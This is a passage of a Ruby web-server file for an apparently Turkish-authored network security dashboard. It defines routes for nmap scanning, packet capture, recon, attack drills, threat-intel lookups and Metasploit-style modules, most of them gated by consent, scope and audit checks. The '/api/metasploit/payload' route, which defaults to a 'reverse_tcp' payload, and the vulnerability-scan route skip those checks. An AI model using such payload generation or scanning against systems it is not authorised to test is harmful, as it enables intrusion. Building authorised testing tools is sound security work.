                                    when 'auth_failed' then 'failed'
                                    else internal[:status].to_s
                                    end
                  emit.call('internal', internal_status, 100)
                else
                  results[:internal_network] = {
                    simulated: false, status: 'skipped',
                    note: 'Pivot kimlik bilgisi verilmedi; gerçek iç ağ keşfi çalıştırılmadı.'
                  }
                  emit.call('internal', 'skipped', 100)
                end
              end

              results[:status] = cancelled.call ? 'cancelled' : 'completed'
            else
              results[:status] = cancelled.call ? 'cancelled' : 'unreachable'
              emit.call('internal', 'skipped', 100) unless cancelled.call
            end
          end

          if cancelled.call
            results[:status] = 'cancelled'
            results[:stages].each do |stage|
              stage[:status] = 'cancelled' if %w[testing scanning detecting pivoting].include?(stage[:status].to_s)
            end
          else
            results[:completed_at] = Time.now.iso8601
          end
        rescue => e
          unless cancelled.call
            results[:status] = 'error'
            results[:error] = safe_text(e.message, 200)
          end
        end

        was_cancelled = cancelled.call
        STATE_MUTEX.synchronize do
          STATE[:remote_sessions][session_id] = results
          STATE[:active_scans].delete(task_id) if task_id
        end
        broadcast(was_cancelled ? 'remote_scan_cancelled' : 'remote_scan_complete', results)
        broadcast('task_done', { task_id: task_id }) if task_id
      end

      session_id
    end

    # ==========================================
    # BROADCAST HELPERS
    # ==========================================
    def self.broadcast(event, data)
      msg = { event: event, data: data, ts: Time.now.to_f }.to_json
      CLIENTS_MUTEX.synchronize do
        dead = []
        CLIENTS.each do |ws|
          begin
            ws.send(msg)
          rescue
            dead << ws
          end
        end
        dead.each { |ws| CLIENTS.delete(ws) }
      end
    end

    def self.update_state(patch)
      STATE_MUTEX.synchronize { STATE.merge!(patch) }
      broadcast('state_update', patch)
    end

    def self.push_alert(alert)
      # severity string veya symbol olarak gelebilir, nil'e karşı guard
      severity_sym = alert[:severity]
      severity_sym = severity_sym.to_sym if severity_sym.respond_to?(:to_sym)
      alert = alert.merge(severity: severity_sym)

      STATE_MUTEX.synchronize do
        STATE[:alerts].unshift(alert)
        STATE[:alerts] = STATE[:alerts].first(100)
        STATE[:threat_score] = [
          STATE[:alerts].sum { |a|
            case a[:severity]
            when :critical then 30
            when :high     then 15
            when :medium   then 5
            else                1
            end
          }, 100
        ].min
        STATE[:score_context] = {
          source: 'alerts',
          at: Time.now.utc.iso8601,
          target: nil,
          summary: nil
        }
      end
      broadcast('alert', alert)
    end

    def self.guess_service(port)
      services = {
        21 => 'FTP', 22 => 'SSH', 23 => 'Telnet', 25 => 'SMTP',
        53 => 'DNS', 80 => 'HTTP', 110 => 'POP3', 143 => 'IMAP',
        443 => 'HTTPS', 3306 => 'MySQL', 3389 => 'RDP', 5432 => 'PostgreSQL',
        8080 => 'HTTP-Proxy', 8443 => 'HTTPS-Alt', 445 => 'SMB',
        5900 => 'VNC', 27017 => 'MongoDB', 6379 => 'Redis',
        9200 => 'Elasticsearch', 1433 => 'MSSQL', 1521 => 'Oracle'
      }
      services[port] || 'Unknown'
    end

    # ==========================================
    # HTTP ROUTES
    # ==========================================
    
    get '/' do
      erb :index
    end

    # Kullanım kılavuzu (yerel dosya; harici içerik yüklenmez)
    get '/guide' do
      content_type 'text/plain; charset=utf-8'
      path = File.join(NetworkAnalyzer.respond_to?(:root) ? NetworkAnalyzer.root : Dir.pwd, 'KULLANIM_KILAVUZU.md')
      File.file?(path) ? File.read(path) : 'KULLANIM_KILAVUZU.md bulunamadı.'
    end

    # ==========================================
    # BÖLÜM KILAVUZU (tüm sekmelerin kullanımı; statik, ağa çıkmaz)
    # ==========================================
    get '/api/guide/sections' do
      content_type :json
      unless defined?(NetworkAnalyzer::SectionGuide)
        return { status: 'unavailable', reason: 'section_guide_unavailable', simulated: false }.to_json
      end
      NetworkAnalyzer::SectionGuide.payload.to_json
    end

    get '/api/guide/section/:key' do
      content_type :json
      unless defined?(NetworkAnalyzer::SectionGuide)
        return { status: 'unavailable', reason: 'section_guide_unavailable', simulated: false }.to_json
      end
      item = NetworkAnalyzer::SectionGuide.for_key(params[:key])
      return { status: 'not_found', reason: 'section_not_found', key: params[:key], simulated: false }.to_json unless item
      { status: 'ok', simulated: false, section: item }.to_json
    end

    # ==========================================
    # 2FA / MFA GÜVENLİK TESTİ (yalnızca defansif, kendi hesabı)
    # ==========================================
    get '/api/mfa/status' do
      content_type :json
      unless defined?(NetworkAnalyzer::MfaAuditor)
        return { status: 'unavailable', reason: 'mfa_auditor_unavailable', simulated: false }.to_json
      end
      NetworkAnalyzer::MfaAuditor.status.to_json
    end

    get '/api/mfa/playbook' do
      content_type :json
      unless defined?(NetworkAnalyzer::MfaAuditor)
        return { status: 'unavailable', reason: 'mfa_auditor_unavailable', simulated: false }.to_json
      end
      NetworkAnalyzer::MfaAuditor.playbook.to_json
    end

    post '/api/mfa/audit' do
      content_type :json
      unless defined?(NetworkAnalyzer::MfaAuditor)
        return { status: 'unavailable', reason: 'mfa_auditor_unavailable', simulated: false }.to_json
      end
      body = json_body
      return consent_denied.to_json unless explicit_consent?(body)
      result = NetworkAnalyzer::MfaAuditor.audit(body)
      if result[:status] == 'completed'
        label = [result[:issuer], result[:account]].map(&:to_s).reject(&:empty?).join(':')
        label = 'own_account' if label.empty?
        stored = result.merge(target: label)
        STATE_MUTEX.synchronize do
          STATE[:mfa_results] ||= []
          STATE[:mfa_results] << stored
          STATE[:mfa_results].shift while STATE[:mfa_results].length > 25
        end
        begin
          NetworkAnalyzer::AuthzScope.audit_action(
            action: 'mfa_audit', target: label,
            result: { score: result[:score], grade: result[:grade],
                      findings: result[:finding_count], code_checked: result[:code_checked] }
          )
        rescue StandardError
          nil
        end
        record_evidence('authz', stored, target: label, source: 'mfa/audit',
                                      note: '2FA/MFA defansif denetimi (secret/kod saklanmaz)')
      end
      result.to_json
    end

    # ==========================================
    # DESTROYLIST THREAT INTELLIGENCE API
    # Tüm dış sorgular consent + authorized ister; hata temiz hüküm sayılmaz.
    # ==========================================
    get '/api/destroy/status' do
      content_type :json
      unless defined?(NetworkAnalyzer::DestroyList)
        return { status: 'unavailable', reason: 'destroy_list_unavailable', simulated: false }.to_json
      end
      begin
        NetworkAnalyzer::DestroyList.new.config.to_json
      rescue StandardError => e
        { status: 'error', reason: 'invalid_configuration', error: e.message.to_s[0, 160], simulated: false }.to_json
      end
    end

    post '/api/destroy/health' do
      content_type :json
      body = json_body
      destroy_execute(body, target: 'api.destroy.tools', source: 'destroy/health') { |c| c.health }.to_json
    end

    post '/api/destroy/stats' do
      content_type :json
      body = json_body
      destroy_execute(body, target: 'api.destroy.tools', source: 'destroy/stats') { |c| c.stats }.to_json
    end

    post '/api/destroy/feeds' do
      content_type :json
      body = json_body
      destroy_execute(body, target: 'api.destroy.tools', source: 'destroy/feeds') { |c| c.feeds }.to_json
    end

    post '/api/destroy/check' do
      content_type :json
      body = json_body
      domain = body['domain'].to_s.strip
      target = domain.empty? ? 'unknown' : domain
      destroy_execute(body, target: target, source: 'destroy/check', record: true) do |c|
        c.check(body['domain'], format: body['format'])
      end.to_json
    end

    post '/api/destroy/bulk' do
      content_type :json
      body = json_body
      list = body['domains']
      target = list.is_a?(Array) ? "bulk:#{list.length}" : 'bulk:invalid'
      destroy_execute(body, target: target, source: 'destroy/bulk', record: true) do |c|
        c.check_bulk(list)
      end.to_json
    end

    post '/api/destroy/search' do
      content_type :json
      body = json_body
      destroy_execute(body, target: body['q'].to_s.strip[0, 120], source: 'destroy/search') do |c|
        c.search(body['q'], limit: body['limit'] || 50)
      end.to_json
    end

    post '/api/destroy/investigate' do
      content_type :json
      body = json_body
      domain = body['domain'].to_s.strip
      destroy_execute(body, target: domain.empty? ? 'unknown' : domain, source: 'destroy/investigate', record: true) do |c|
        c.investigate(body['domain'])
      end.to_json
    end

    post '/api/destroy/intel' do
      content_type :json
      body = json_body
      domain = body['domain'].to_s.strip
      destroy_execute(body, target: domain.empty? ? 'unknown' : domain, source: 'destroy/intel', record: true) do |c|
        c.intel(body['domain'])
      end.to_json
    end

    post '/api/destroy/intel-search' do
      content_type :json
      body = json_body
      destroy_execute(body, target: body['q'].to_s.strip[0, 120], source: 'destroy/intel-search') do |c|
        c.intel_search(body['q'], limit: body['limit'] || 5)
      end.to_json
    end

    post '/api/destroy/similar' do
      content_type :json
      body = json_body
      domain = body['domain'].to_s.strip
      destroy_execute(body, target: domain.empty? ? 'unknown' : domain, source: 'destroy/similar') do |c|
        c.similar(body['domain'], limit: body['limit'] || 50)
      end.to_json
    end

    post '/api/destroy/campaign' do
      content_type :json
      body = json_body
      target = [body['brand'], body['kit']].compact.join(':')[0, 120]
      destroy_execute(body, target: target.empty? ? '*' : target, source: 'destroy/campaign') do |c|
        c.campaign(brand: body['brand'], kit: body['kit'],
                   limit: body['limit'] || 50, offset: body['offset'] || 0)
      end.to_json
    end

    post '/api/destroy/feed' do
      content_type :json
      body = json_body
      list = body['list'].to_s.strip
      destroy_execute(body, target: "feed:#{list}", source: 'destroy/feed') do |c|
        c.feed(list, format: body['format'] || 'json', max_bytes: body['max_bytes'] || 262_144)
      end.to_json
    end

    post '/api/destroy/delta' do
      content_type :json
      body = json_body
      list = body['list'].to_s.strip
      destroy_execute(body, target: "delta:#{list}", source: 'destroy/delta') do |c|
        c.delta(list, since: body['since'], limit: body['limit'] || 50_000)
      end.to_json
    end

    # ==========================================
    # TERS PROXY / ARAÇLAR (yalnızca 127.0.0.1 bind, sabit upstream)
    # ==========================================
    get '/api/proxy/status' do
      content_type :json
      unless defined?(NetworkAnalyzer::ReverseProxy)
        return { status: 'unavailable', reason: 'reverse_proxy_unavailable', simulated: false }.to_json
      end
      runtime = STATE_MUTEX.synchronize { STATE[:proxy_runtime] }
      NetworkAnalyzer::ReverseProxy.status(runtime).to_json
    end

    post '/api/proxy/plan' do
      content_type :json
      unless defined?(NetworkAnalyzer::ReverseProxy)
        return { status: 'unavailable', reason: 'reverse_proxy_unavailable', simulated: false }.to_json
      end
      NetworkAnalyzer::ReverseProxy.plan(json_body).to_json
    end

    post '/api/proxy/start' do
      content_type :json
      unless defined?(NetworkAnalyzer::ReverseProxy)
        return { status: 'unavailable', reason: 'reverse_proxy_unavailable', simulated: false }.to_json
      end
      audit = lambda do |payload|
        NetworkAnalyzer::AuthzScope.audit_action(**payload) if defined?(NetworkAnalyzer::AuthzScope)
      rescue StandardError
        nil
      end
      NetworkAnalyzer::ReverseProxy.start(json_body, state: STATE, mutex: STATE_MUTEX, audit: audit).to_json
    end

    post '/api/proxy/stop' do
      content_type :json
      unless defined?(NetworkAnalyzer::ReverseProxy)
        return { status: 'unavailable', reason: 'reverse_proxy_unavailable', simulated: false }.to_json
      end
      audit = lambda do |payload|
        NetworkAnalyzer::AuthzScope.audit_action(**payload) if defined?(NetworkAnalyzer::AuthzScope)
      rescue StandardError
        nil
      end
      NetworkAnalyzer::ReverseProxy.stop(state: STATE, mutex: STATE_MUTEX, audit: audit).to_json
    end

    # ==========================================
    # SALDIRI ZİNCİRİ TATBİKATI (sentetik, masa başı; gerçek saldırı yok)
    # Kanıt havuzuna/53 bölümlük rapora YAZILMAZ; ayrı tatbikat raporu.
    # ==========================================
    get '/api/drill/status' do
      content_type :json
      unless defined?(NetworkAnalyzer::AttackDrill)
        return { status: 'unavailable', reason: 'attack_drill_unavailable', simulated: true, synthetic: true, not_evidence: true }.to_json
      end
      scope = defined?(NetworkAnalyzer::AuthzScope) ? NetworkAnalyzer::AuthzScope.load_scope : {}
      NetworkAnalyzer::AttackDrill.status(
        default_target: NetworkAnalyzer::AttackDrill::DEFAULT_TARGET,
        authorized_targets: Array(scope[:targets])
      ).to_json
    end

    get '/api/drill/runs' do
      content_type :json
      unless defined?(NetworkAnalyzer::AttackDrill)
        return { status: 'unavailable', reason: 'attack_drill_unavailable', simulated: true, synthetic: true, not_evidence: true }.to_json
      end
      NetworkAnalyzer::AttackDrill.list_runs.to_json
    end

    post '/api/drill/start' do
      content_type :json
      unless defined?(NetworkAnalyzer::AttackDrill)
        return { status: 'unavailable', reason: 'attack_drill_unavailable', simulated: true, synthetic: true, not_evidence: true }.to_json
      end
      body = json_body
      return consent_denied.merge(simulated: true, synthetic: true, not_evidence: true).to_json unless explicit_consent?(body)
      audit = lambda do |payload|
        NetworkAnalyzer::AuthzScope.audit_action(**payload) if defined?(NetworkAnalyzer::AuthzScope)
      rescue StandardError
        nil
      end
      scope_check = lambda do |h|
        if defined?(NetworkAnalyzer::AuthzScope)
          res = NetworkAnalyzer::AuthzScope.authorized?(h, 'scan')
          res.is_a?(Array) ? res[0] : res
        else
          false
        end
      end
      result = NetworkAnalyzer::AttackDrill.start(
        scenario: body['scenario'] || NetworkAnalyzer::AttackDrill::DEFAULT_SCENARIO,
        target: body['target'],
        consent: body['consent'],
        authorized: body['authorized'],
        controls: body['controls'].is_a?(Hash) ? body['controls'] : {},
        scope_check: scope_check,
        audit: audit
      )
      # Sadece bu modülün bellek içi tatbikat kayıtları; EvidenceStore'a yazılmaz.
      result.to_json
    end

    post '/api/drill/answer' do
      content_type :json
      unless defined?(NetworkAnalyzer::AttackDrill)
        return { status: 'unavailable', reason: 'attack_drill_unavailable', simulated: true, synthetic: true, not_evidence: true }.to_json
      end
      body = json_body
      return consent_denied.merge(simulated: true, synthetic: true, not_evidence: true).to_json unless explicit_consent?(body)
      audit = lambda do |payload|
        NetworkAnalyzer::AuthzScope.audit_action(**payload) if defined?(NetworkAnalyzer::AuthzScope)
      rescue StandardError
        nil
      end
      NetworkAnalyzer::AttackDrill.answer(
        run_id: body['run_id'],
        step_id: body['step_id'],
        choice: body['choice'],
        consent: body['consent'],
        authorized: body['authorized'],
        audit: audit
      ).to_json
    end

    get '/api/drill/run/:id' do
      content_type :json
      unless defined?(NetworkAnalyzer::AttackDrill)
        return { status: 'unavailable', reason: 'attack_drill_unavailable', simulated: true, synthetic: true, not_evidence: true }.to_json
      end
      NetworkAnalyzer::AttackDrill.get_run(params[:id]).to_json
    end

    get '/api/drill/report/:id' do
      content_type :json
      unless defined?(NetworkAnalyzer::AttackDrill)
        return { status: 'unavailable', reason: 'attack_drill_unavailable', simulated: true, synthetic: true, not_evidence: true }.to_json
      end
      NetworkAnalyzer::AttackDrill.report(params[:id], format: params[:format] || 'json').to_json
    end

    post '/api/drill/reset' do
      content_type :json
      body = json_body
      return consent_denied.merge(simulated: true, synthetic: true, not_evidence: true).to_json unless explicit_consent?(body)
      unless defined?(NetworkAnalyzer::AttackDrill)
        return { status: 'unavailable', reason: 'attack_drill_unavailable', simulated: true, synthetic: true, not_evidence: true }.to_json
      end
      NetworkAnalyzer::AttackDrill.reset!.merge(simulated: true, synthetic: true, not_evidence: true).to_json
    end

    # ==========================================
    # BİLGİ TOPLAMA TABANI (ReconBase) — yetkili hedefte gerçek, salt-okunur keşif
    # consent=true + authorized=true + AuthzScope scan kapısı; sahte sonuç yok.
    # ==========================================
    get '/api/recon/status' do
      content_type :json
      unless defined?(NetworkAnalyzer::ReconBase)
        return { status: 'unavailable', reason: 'recon_base_unavailable', simulated: false }.to_json
      end
      scope = defined?(NetworkAnalyzer::AuthzScope) ? NetworkAnalyzer::AuthzScope.load_scope : {}
      NetworkAnalyzer::ReconBase.status(
        default_target: NetworkAnalyzer::ReconBase::DEFAULT_TARGET,
        authorized_targets: Array(scope[:targets])
      ).to_json
    end

    get '/api/recon/playbook' do
      content_type :json
      unless defined?(NetworkAnalyzer::ReconBase)
        return { status: 'unavailable', reason: 'recon_base_unavailable', simulated: false }.to_json
      end
      NetworkAnalyzer::ReconBase.playbook.to_json
    end

    get '/api/recon/results' do
      content_type :json
      rows = STATE_MUTEX.synchronize { (STATE[:recon_results] || []).last(50).dup }
      { status: 'ok', count: rows.length, results: rows, simulated: false }.to_json
    end

    post '/api/recon/run' do
      content_type :json
      unless defined?(NetworkAnalyzer::ReconBase)
        return { status: 'unavailable', reason: 'recon_base_unavailable', simulated: false }.to_json
      end
      body = json_body
      return consent_denied.to_json unless explicit_consent?(body)
      audit = lambda do |payload|
        NetworkAnalyzer::AuthzScope.audit_action(**payload) if defined?(NetworkAnalyzer::AuthzScope)
      rescue StandardError
        nil
      end
      scope_check = lambda do |host, action|
        if defined?(NetworkAnalyzer::AuthzScope)
          res = NetworkAnalyzer::AuthzScope.authorized?(host, action || 'scan')
          res.is_a?(Array) ? res[0] : res
        else
          false
        end
      end
      result = NetworkAnalyzer::ReconBase.run(
        action: body['action'],
        target: body['target'],
        consent: body['consent'],
        authorized: body['authorized'],
        params: body['params'].is_a?(Hash) ? body['params'] : {},
        scope_check: scope_check,
        audit: audit
      )
      if result[:status] == 'completed' &&
         defined?(NetworkAnalyzer::EvidenceStore) &&
         NetworkAnalyzer::EvidenceStore.recordable_result?(result)
        stored = result.merge(source: 'recon_base', recorded_at: Time.now.utc.iso8601)
        STATE_MUTEX.synchronize do
          STATE[:recon_results] ||= []
          STATE[:recon_results] << stored
          STATE[:recon_results].shift while STATE[:recon_results].length > 50
        end
        result = stored
      end
      result.to_json
    end

    # ==========================================
    # SALDIRI TABANI (AttackBase) — yetkili hedefte zararsız doğrulama
    # consent=true + authorized=true + AuthzScope vuln kapısı; exploit/brute-force yok.
    # ==========================================
    get '/api/attack/status' do
      content_type :json
      unless defined?(NetworkAnalyzer::AttackBase)
        return { status: 'unavailable', reason: 'attack_base_unavailable', simulated: false }.to_json
      end
      scope = defined?(NetworkAnalyzer::AuthzScope) ? NetworkAnalyzer::AuthzScope.load_scope : {}
      NetworkAnalyzer::AttackBase.status(
        default_target: NetworkAnalyzer::AttackBase::DEFAULT_TARGET,
        authorized_targets: Array(scope[:targets])
      ).to_json
    end

    get '/api/attack/playbook' do
      content_type :json
      unless defined?(NetworkAnalyzer::AttackBase)
        return { status: 'unavailable', reason: 'attack_base_unavailable', simulated: false }.to_json
      end
      NetworkAnalyzer::AttackBase.playbook.to_json
    end

    get '/api/attack/results' do
      content_type :json
      rows = STATE_MUTEX.synchronize { (STATE[:attack_results] || []).last(50).dup }
      { status: 'ok', count: rows.length, results: rows, simulated: false }.to_json
    end

    post '/api/attack/run' do
      content_type :json
      unless defined?(NetworkAnalyzer::AttackBase)
        return { status: 'unavailable', reason: 'attack_base_unavailable', simulated: false }.to_json
      end
      body = json_body
      return consent_denied.to_json unless explicit_consent?(body)
      audit = lambda do |payload|
        NetworkAnalyzer::AuthzScope.audit_action(**payload) if defined?(NetworkAnalyzer::AuthzScope)
      rescue StandardError
        nil
      end
      scope_check = lambda do |host, action|
        if defined?(NetworkAnalyzer::AuthzScope)
          res = NetworkAnalyzer::AuthzScope.authorized?(host, action || 'vuln')
          res.is_a?(Array) ? res[0] : res
        else
          false
        end
      end
      result = NetworkAnalyzer::AttackBase.run(
        action: body['action'],
        target: body['target'],
        consent: body['consent'],
        authorized: body['authorized'],
        params: body['params'].is_a?(Hash) ? body['params'] : {},
        scope_check: scope_check,
        audit: audit
      )
      if result[:status] == 'completed' &&
         defined?(NetworkAnalyzer::EvidenceStore) &&
         NetworkAnalyzer::EvidenceStore.recordable_result?(result)
        stored = result.merge(source: 'attack_base', recorded_at: Time.now.utc.iso8601)
        STATE_MUTEX.synchronize do
          STATE[:attack_results] ||= []
          STATE[:attack_results] << stored
          STATE[:attack_results].shift while STATE[:attack_results].length > 50
        end
        result = stored
      end
      result.to_json
    end

    get '/api/state' do
      content_type :json
      STATE_MUTEX.synchronize { STATE.to_json }
    end

    # Sistemdeki gerçek ağ arayüzleri (ifconfig / Get-NetAdapter karşılığı)
    get '/api/network/interfaces' do
      content_type :json
      interfaces = NetworkAnalyzer::DashboardServer.list_interfaces
      active = STATE_MUTEX.synchronize { STATE[:current_network]&.[](:interface) }
      { interfaces: interfaces, active_interface: active, count: interfaces.length }.to_json
    end

    # Network Discovery
    get '/api/network/current' do
      content_type :json
      # Aynı anda gelen istekler / hızlı yenilemeler için 15 sn kısa önbellek.
      # ?force=1 ile gerçek yeniden tarama zorlanır.
      force = params[:force].to_s == '1' || params[:refresh].to_s == '1'
      cached = STATE_MUTEX.synchronize { STATE[:network_current_cache] }
      if !force && cached && (Time.now - cached[:at]).to_f < 15
        return cached[:payload].to_json
      end

      network = NetworkAnalyzer::DashboardServer.discover_current_network
      if network
        net_state = STATE_MUTEX.synchronize { STATE[:current_network] = network }
      else
        net_state = STATE_MUTEX.synchronize { STATE[:current_network] }
      end
      devices = net_state ? NetworkAnalyzer::DashboardServer.scan_network_devices(net_state) : []
      
      STATE_MUTEX.synchronize do
        STATE[:current_network] = network
        STATE[:discovered_ips] = devices.map { |d| d[:ip] }
        STATE[:interface] = network&.[](:interface)
        STATE[:gateway] = network&.[](:gateway)
        devices.each { |d| STATE[:hosts][d[:ip]] = d }
      end

      payload = { network: network, devices: devices, device_count: devices.length, scan_time: Time.now.to_s }
      STATE_MUTEX.synchronize { STATE[:network_current_cache] = { at: Time.now, payload: payload } }
      payload.to_json
    end

    # Network Events
    get '/api/network/events' do
      content_type :json
      events = STATE_MUTEX.synchronize { STATE[:network_events] || [] }
      { events: events, count: events.length }.to_json
    end

    # Nmap Routes
    post '/api/nmap/scan' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      target = body['target'].to_s.strip
      return { error: 'No target specified' }.to_json if target.empty?
      allowed, scope_info = NetworkAnalyzer::AuthzScope.authorized?(target, 'scan')
      unless allowed
        return { error: 'target_out_of_scope', target: target, detail: scope_info }.to_json
      end
      unless NetworkAnalyzer::ToolIntegration.which('nmap')
        return {
          status: 'error', error: 'nmap_binary_unavailable',
          message: NetworkAnalyzer::DashboardServer.nmap_unavailable_message,
          target: target, method: 'real_nmap_binary'
        }.to_json
      end
      nmap_options = {
        scan_type: body['scan_type'] || 'syn',
        ports: body['ports'] || '1-1000',
        os_detect: body['os_detect'] != false,
        script_scan: body['script_scan'] != false,
        host_discovery: body['host_discovery'] != false,
        security_audit: body['security_audit'] != false,
        service_scan: body['service_scan'] != false,
        traceroute: body['traceroute'] == true,
        show_filtered: body['show_filtered'] || false,
        show_closed: body['show_closed'] || false,
        zombie: body['zombie'], relay: body['relay'], scanflags: body['scanflags'],
        combine_udp: body['combine_udp'] == true, combine_sctp: body['combine_sctp'] == true,
        discovery_probes: Array(body['discovery_probes']),
        discovery_ports: body['discovery_ports'] || '80,443',
        discovery_udp_ports: body['discovery_udp_ports'] || '40125',
        discovery_sctp_ports: body['discovery_sctp_ports'] || '80',
        discovery_protocols: body['discovery_protocols'] || '1,2,4',
        ping_only: body['ping_only'] == true,
        disable_arp_ping: body['disable_arp_ping'] == true,
        timing: body['timing'] || '4',
        max_rate: body['max_rate'], max_retries: body['max_retries'],
        reason: body['reason'] != false,
        timeout: body['timeout'] || 180,
        delay: body['delay'] || 0.01
      }

      begin
        flags = NetworkAnalyzer::DashboardServer.build_nmap_flags(nmap_options)
      rescue ArgumentError => e
        return { error: e.message }.to_json
      end

      # Idle/FTP-bounce üçüncü taraf bir host kullanır; yalnızca yetkili kapsamda izin ver.
      [nmap_options[:zombie], nmap_options[:relay]].compact.each do |endpoint|
        host = endpoint.to_s.split('@').last.to_s.split(':').first
        next if host.empty?
        relay_ok, relay_scope = NetworkAnalyzer::AuthzScope.authorized?(host, 'scan')
        return { error: 'target_out_of_scope', target: host, detail: relay_scope }.to_json unless relay_ok
      end

      NetworkAnalyzer::AuthzScope.audit_action(action: 'nmap_scan', target: target,
                                               result: { method: 'real_nmap_binary', scan_type: nmap_options[:scan_type] })

      scan_id = NetworkAnalyzer::DashboardServer.nmap_scan(target, nmap_options)
      
      { scan_id: scan_id, status: 'started', target: target, method: 'real_nmap_binary' }.to_json
    end

    get '/api/nmap/status/:scan_id' do
      content_type :json
      scan = STATE_MUTEX.synchronize { STATE[:nmap_results][params[:scan_id]] }
      scan ? scan.to_json : { error: 'Scan not found' }.to_json
    end

    get '/api/nmap/results/:scan_id' do
      content_type :json
      scan = STATE_MUTEX.synchronize { STATE[:nmap_results][params[:scan_id]] }
      scan ? scan.to_json : { error: 'Scan not found' }.to_json
    end

    get '/api/nmap/active' do
      content_type :json
      active = STATE_MUTEX.synchronize { STATE[:active_scans] || {} }
      { active_scans: active, count: active.length }.to_json
    end

    post '/api/nmap/cancel/:scan_id' do
      content_type :json
      scan_id = params[:scan_id]
      NetworkAnalyzer::DashboardServer.cancel_nmap_scan(scan_id)
      { status: 'cancelled', scan_id: scan_id }.to_json
    end

    # Packet Capture — gerçek tshark/tcpdump/pktmon akışı
    get '/api/capture/status' do
      content_type :json
      snap = STATE_MUTEX.synchronize do
        {
          capturing: STATE[:capturing], backend: STATE[:capture_backend],
          interface: STATE[:capture_interface], filter: STATE[:capture_filter],
          error: STATE[:capture_error], pid: STATE[:capture_pid],
          started: STATE[:capture_started], packets_total: STATE[:packets_total]
        }
      end
      snap.merge(capabilities: NetworkAnalyzer::DashboardServer.capture_capabilities).to_json
    end

    post '/api/capture/start' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      result = NetworkAnalyzer::DashboardServer.start_packet_capture(body['interface'], body['filter'])
      status result[:status] == 'error' ? 503 : 200
      result.to_json
    end

    post '/api/capture/stop' do
      content_type :json
      NetworkAnalyzer::DashboardServer.stop_packet_capture.to_json
    end

    get '/api/capture/packets' do
      content_type :json
      limit = (params[:limit] || 100).to_i
      filter = params[:filter]
      
      packets = STATE_MUTEX.synchronize do
        pkts = STATE[:captured_packets].dup
        if filter
          f = filter.downcase
          pkts = pkts.select { |p| 
            p[:protocol]&.downcase == f || 
            p[:src_ip]&.include?(f) || 
            p[:dst_ip]&.include?(f)
          }
        end
        pkts.last(limit)
      end
      
      { packets: packets, total: STATE[:packets_total] }.to_json
    end

    # Device Usage
    get '/api/devices/usage' do
      content_type :json
      snapshot = STATE_MUTEX.synchronize do
        usage = STATE[:device_usage] || {}
        known = (STATE[:discovered_ips] || []).map(&:to_s)
        ips = (usage.keys.map(&:to_s) + known).uniq
        total_in  = usage.values.sum { |v| v[:in].to_i }
        total_out = usage.values.sum { |v| v[:out].to_i }
        rows = ips.map do |ip|
          v = usage[ip] || usage[ip.to_sym] || {}
          in_b  = v[:in].to_i
          out_b = v[:out].to_i
          {
            ip: ip,
            in_bytes: in_b,
            out_bytes: out_b,
            total_bytes: in_b + out_b,
            in_mb:  (in_b  / 1048576.0).round(2),
            out_mb: (out_b / 1048576.0).round(2),
            total_mb: ((in_b + out_b) / 1048576.0).round(2),
            packets: v[:packets].to_i,
            in_pct:  total_in.positive?  ? ((in_b  / total_in.to_f) * 100).round(1) : 0.0,
            out_pct: total_out.positive? ? ((out_b / total_out.to_f) * 100).round(1) : 0.0,
            last_seen: v[:last_seen]
          }
        end
        {
          devices: rows.sort_by { |r| -r[:total_bytes] },
          total_in_mb:  (total_in  / 1048576.0).round(2),
          total_out_mb: (total_out / 1048576.0).round(2),
          total_packets: usage.values.sum { |v| v[:packets].to_i },
          timestamp: Time.now.to_s
        }
      end
      snapshot.to_json
    end

    # Metasploit Modules
    post '/api/metasploit/vulnerability' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      target = body['target'].to_s.strip
      return { error: 'No target' }.to_json if target.empty?
      
      Thread.new do
        results = NetworkAnalyzer::DashboardServer.scan_vulnerabilities(target, body['ports'])
        NetworkAnalyzer::DashboardServer.broadcast('vuln_scan_complete', results)
      end
      
      { status: 'scanning', message: 'Vulnerability scan started' }.to_json
    end

    post '/api/metasploit/payload' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      payload_type = body['payload_type'] || 'reverse_tcp'
      
      payload = NetworkAnalyzer::DashboardServer.generate_payload(payload_type, body['options'] || {})
      { payload: payload }.to_json
    end

    get '/api/metasploit/auxiliary' do
      content_type :json
      results = STATE_MUTEX.synchronize { (STATE[:auxiliary_results] || {}).dup }
      { results: results, count: results.length }.to_json
    end

    get '/api/metasploit/auxiliary/:task_id' do
      content_type :json
      task_id = params[:task_id].to_s
      result = STATE_MUTEX.synchronize { (STATE[:auxiliary_results] || {})[task_id] }
      (result || { status: 'not_found', task_id: task_id }).to_json
    end

    post '/api/metasploit/auxiliary' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      body = {} unless body.is_a?(Hash)
      raw_target = body['target'].to_s.strip
      return { error: 'No target' }.to_json if raw_target.empty?
      target = safe_target(raw_target)
      return { error: 'invalid_target' }.to_json unless target
      raw_module = body['module'] || body['scan_type'] || 'scanner_port'
      module_name = NetworkAnalyzer::DashboardServer.normalize_auxiliary_module(raw_module, fallback: nil)
      return { status: 'error', error: 'unknown_auxiliary_module', module: raw_module.to_s }.to_json if module_name.nil?
      aux_action = NetworkAnalyzer::DashboardServer.auxiliary_action_for(module_name)

      unless explicit_consent?(body)
        denial = consent_denied.merge(target: target, module: module_name, action: aux_action)
        begin
          NetworkAnalyzer::AuthzScope.audit_action(
            action: 'auxiliary_run', target: target,
            result: { status: 'denied', reason: 'consent_required', module: module_name.to_s,
                      action: aux_action, source: 'metasploit_auxiliary' }
          )
        rescue StandardError
          nil
        end
        return denial.to_json
      end

      allowed, scope_info = NetworkAnalyzer::AuthzScope.authorized?(target, aux_action)
      unless allowed
        denial = {
          status: 'denied', reason: 'target_out_of_scope', error: 'target_out_of_scope',
          target: target, module: module_name, action: aux_action,
          detail: scope_info, simulated: false
        }
        begin
          NetworkAnalyzer::AuthzScope.audit_action(
            action: 'auxiliary_run', target: target,
            result: { status: 'denied', reason: 'target_out_of_scope', module: module_name.to_s,
                      action: aux_action, detail: scope_info.to_s[0, 160],
                      source: 'metasploit_auxiliary' }
          )
        rescue StandardError
          nil
        end
        return denial.to_json
      end

      begin
        NetworkAnalyzer::AuthzScope.audit_action(
          action: 'auxiliary_run', target: target,
          result: { status: 'allowed', module: module_name.to_s, action: aux_action,
                    consent: true, authorized: true, source: 'metasploit_auxiliary' }
        )
      rescue StandardError
        nil
      end

      task_id = SecureRandom.hex(8)
